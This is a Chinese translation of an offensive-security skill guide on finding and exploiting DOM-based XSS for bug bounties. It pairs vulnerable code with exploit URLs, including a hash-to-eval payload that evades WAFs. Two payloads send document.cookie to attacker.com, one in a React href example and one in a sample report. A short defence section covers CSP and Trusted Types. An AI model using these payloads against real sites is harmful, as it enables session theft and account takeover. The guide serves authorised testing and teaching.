---
name: dom-based-cross-site-scripting-xss
title: 基于 DOM 的跨站脚本（XSS）
description: 识别并利用基于 DOM 的跨站脚本（XSS）漏洞——恶意 Payload 完全通过不安全的 JavaScript 执行在受害者浏览器内运行，往往能彻底绕过服务端 WAF。
platforms: [all]
severity_hint: 按实际影响评估（原难度：advanced）
tags: [xss, dom-xss, cross-site-scripting, javascript, bug-bounty, owasp-top-10]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/web-vulnerabilities/dom-based-cross-site-scripting-xss/SKILL.md
license: Apache-2.0
author: CyberSkills-Elite
---

# 基于 DOM 的跨站脚本（XSS）

## 使用场景
- 在审计基于 React、Angular 或 Vue 构建、依赖客户端路由与渲染的现代单页应用（SPA）时。
- 当标准的反射型或存储型 XSS Payload 被服务器的 Web 应用防火墙（WAF）捕获，但 Payload 却在 URL 片段（`#`）中被处理时。
- 用于窃取用户会话 Cookie、通过 XSS 执行跨站请求伪造（CSRF），或记录目标用户的击键。

## 前置条件
- 漏洞赏金项目授予的授权范围与目标 URL
- 已配置浏览器代理的 Burp Suite Professional（或 Community）
- 熟悉 OWASP Top 10 与常见 Web 漏洞类别
- 用于模糊测试与枚举的 SecLists 字典

## 工作流程

### 阶段 1：理解 Source 与 Sink

```javascript
// 概念：当应用的客户端 JavaScript 以不安全的方式处理来自不可信“Source”的数据时，
// 就会发生 DOM XSS，通常是将该数据写入危险的“Sink”。

// Source（攻击者控制输入的位置）：
// location.search, location.hash, document.referrer, window.name

// Sink（代码执行的位置）：
// eval(), setTimeout(), document.write(), element.innerHTML, location.href
```

### 阶段 2：利用 `location.search` 到 `innerHTML`

```html
<!-- 存在漏洞的应用代码： -->
<script>
    // 从 URL 的 Search 参数读取（?query=...）
    let params = new URLSearchParams(window.location.search);
    let userQuery = params.get("query");
    
    // 未经转义直接写入 DOM
    document.getElementById("search-results").innerHTML = "Results for: " + userQuery;
</script>

<!-- 漏洞利用： -->
<!-- 访问：https://target.com/search?query=<img src=x onerror=alert(document.domain)> -->
<!-- 浏览器会解析通过 innerHTML 插入的 `<img>` 标签。图片加载失败，触发恶意的 onerror JavaScript。 -->
```

### 阶段 3：利用 `location.hash`（绕过 WAF）

```javascript
// 概念：浏览器不会把 URL 片段（`#` 之后的任何内容）发送给服务器。
// 因此，服务端 WAF 无法检测注入到 hash 中的 Payload。

// 存在漏洞的应用代码：
window.onload = function() {
    // 直接从片段读取（例如 #greetingMessage）
    var hash = window.location.hash.substring(1); 
    if(hash) {
        // 危险 SINK：将字符串作为 JavaScript 代码执行
        eval("console.log('" + hash + "');"); 
    }
}

// 漏洞利用：
// 访问：https://target.com/profile#');alert(document.cookie);//
//
// eval 函数收到：eval("console.log('');alert(document.cookie);//');");
// WAF 永远看不到 `alert(document.cookie)`，因为它位于 `#` 之中。
```

### 阶段 4：绕过 React / 现代框架

```javascript
// 概念：React 通常通过对变量进行编码（{likeThis}）来防御 XSS。
// 然而，开发者会使用 `dangerouslySetInnerHTML` 或错误地处理 `javascript:` URI。

// 存在漏洞的 React 组件：
function UserProfile({ websiteUrl }) {
    // 攻击者控制 `websiteUrl`。React 会阻止 <script> 标签，但不会阻止恶意 URL。
    return (
        <a href={websiteUrl}>Click to visit my website</a>
    );
}

// 漏洞利用：
// 攻击者在数据库中将个人资料的网站 URL 设置为：
// `javascript:fetch('https://attacker.com/?cookie='+document.cookie)`
// 
// 当受害者点击该链接时，JavaScript 会在该 SPA 的上下文中执行。
```

#### 决策点 🔀
```mermaid
flowchart TD
    A[Analyze Client-Side JS] --> B{Find a Source}
    B -->|location.search / .hash| C{Trace data flow to a Sink}
    C -->|`innerHTML` or `.html()`| D[Inject HTML tags e.g., `<img src=x onerror=...>`]
    C -->|`eval()`, `setTimeout()`| E[Inject JS syntax directly e.g., `"-alert(1)-"`]
    C -->|`location.href` or `<a>` href| F[Inject JS URI e.g., `javascript:alert(1)`]
    D --> G[Is it filtered?]
    G -->|Yes| H[Try encoding, uppercase, SVG tags, or DOM Clobbering]
    G -->|No| I[Execute XSS Payload]
```


## 🔵 蓝队检测与防御
- **上下文感知转义**：绝不要将不可信数据直接插入 `innerHTML` 等高风险 Sink。改用 `textContent` 或 `innerText`，它们会将输入严格视为文本，把 HTML 标签作为字符串无害地渲染。
- **Trusted Types API**：强制执行 Trusted Types 内容安全策略（CSP）响应头。这会强制所有写入危险 DOM Sink 的 JavaScript 先让数据通过已定义的净化函数，从设计上几乎消除 DOM XSS。
- **严格 CSP**：实施严格的内容安全策略（`script-src 'self'`）。阻止内联脚本（`<script>...</script>`）的执行，并严格禁止 `eval()` 与 `unsafe-inline`。

## 关键概念
| 概念 | 描述 |
|---------|-------------|
| DOM（文档对象模型） | HTML 页面在浏览器内部的结构化表示。JavaScript 会动态地与 DOM 交互并修改它 |
| Source | 攻击者可控制的 JavaScript 属性（例如 `location.hash`、`document.referrer`） |
| Sink | 在接收到数据时会执行代码或渲染 HTML 的 JavaScript 函数或 DOM 对象（例如 `eval()`、`document.write()`） |
| DOM Clobbering | 一种高级 XSS 技术，通过注入带有特定 `id` 或 `name` 属性的 HTML 元素，覆盖应用所使用的全局 JavaScript 变量 |

## 输出格式
```
漏洞赏金报告：经由 `location.hash` 到 `eval()` 的 DOM XSS
==========================================================
漏洞：基于 DOM 的跨站脚本（OWASP A03:2021）
严重程度：高（CVSS 8.2）
目标：`https://app.company.com/dashboard`

描述：
主仪表盘页面存在一个基于 DOM 的 XSS 漏洞，涉及对 URL hash 片段的客户端处理。该应用使用了一段遗留的定制脚本，读取 `window.location.hash` 以确定自定义问候主题。

该脚本在 `app-bundle.js` 第 412 行将该变量直接传入 `eval()` 语句，未做任何净化或类型检查。由于 Payload 完全存在于 URL 片段（`#`）之中，它永远不会被传输到后端服务器，从而彻底绕过了 Akamai WAF。

复现步骤：
1. 确保你在目标应用上拥有一个活跃的受害者会话。
2. 访问以下包含 Payload 的构造 URL：
   `https://app.company.com/dashboard#");fetch('https://attacker.com/log?cookie='+btoa(document.cookie));//`
3. JavaScript 在受害者的浏览器上下文中执行。
4. 受害者的活动会话 Cookie 被编码并传输到攻击者控制的外部域名。

影响：
任何点击该恶意链接的用户都将遭遇完整账户接管。由于可绕过 WAF，该链接可通过钓鱼活动大范围传播而不被边界检测发现。
```


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- PortSwigger: [DOM-based XSS](https://portswigger.net/web-security/cross-site-scripting/dom-based)
- OWASP: [DOM based XSS Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/DOM_based_XSS_Prevention_Cheat_Sheet.html)
- Google Developers: [Prevent DOM-based cross-site scripting vulnerabilities with Trusted Types](https://web.dev/trusted-types/)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/web-vulnerabilities/dom-based-cross-site-scripting-xss/SKILL.md)
> 作者：CyberSkills-Elite；许可证：Apache-2.0
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
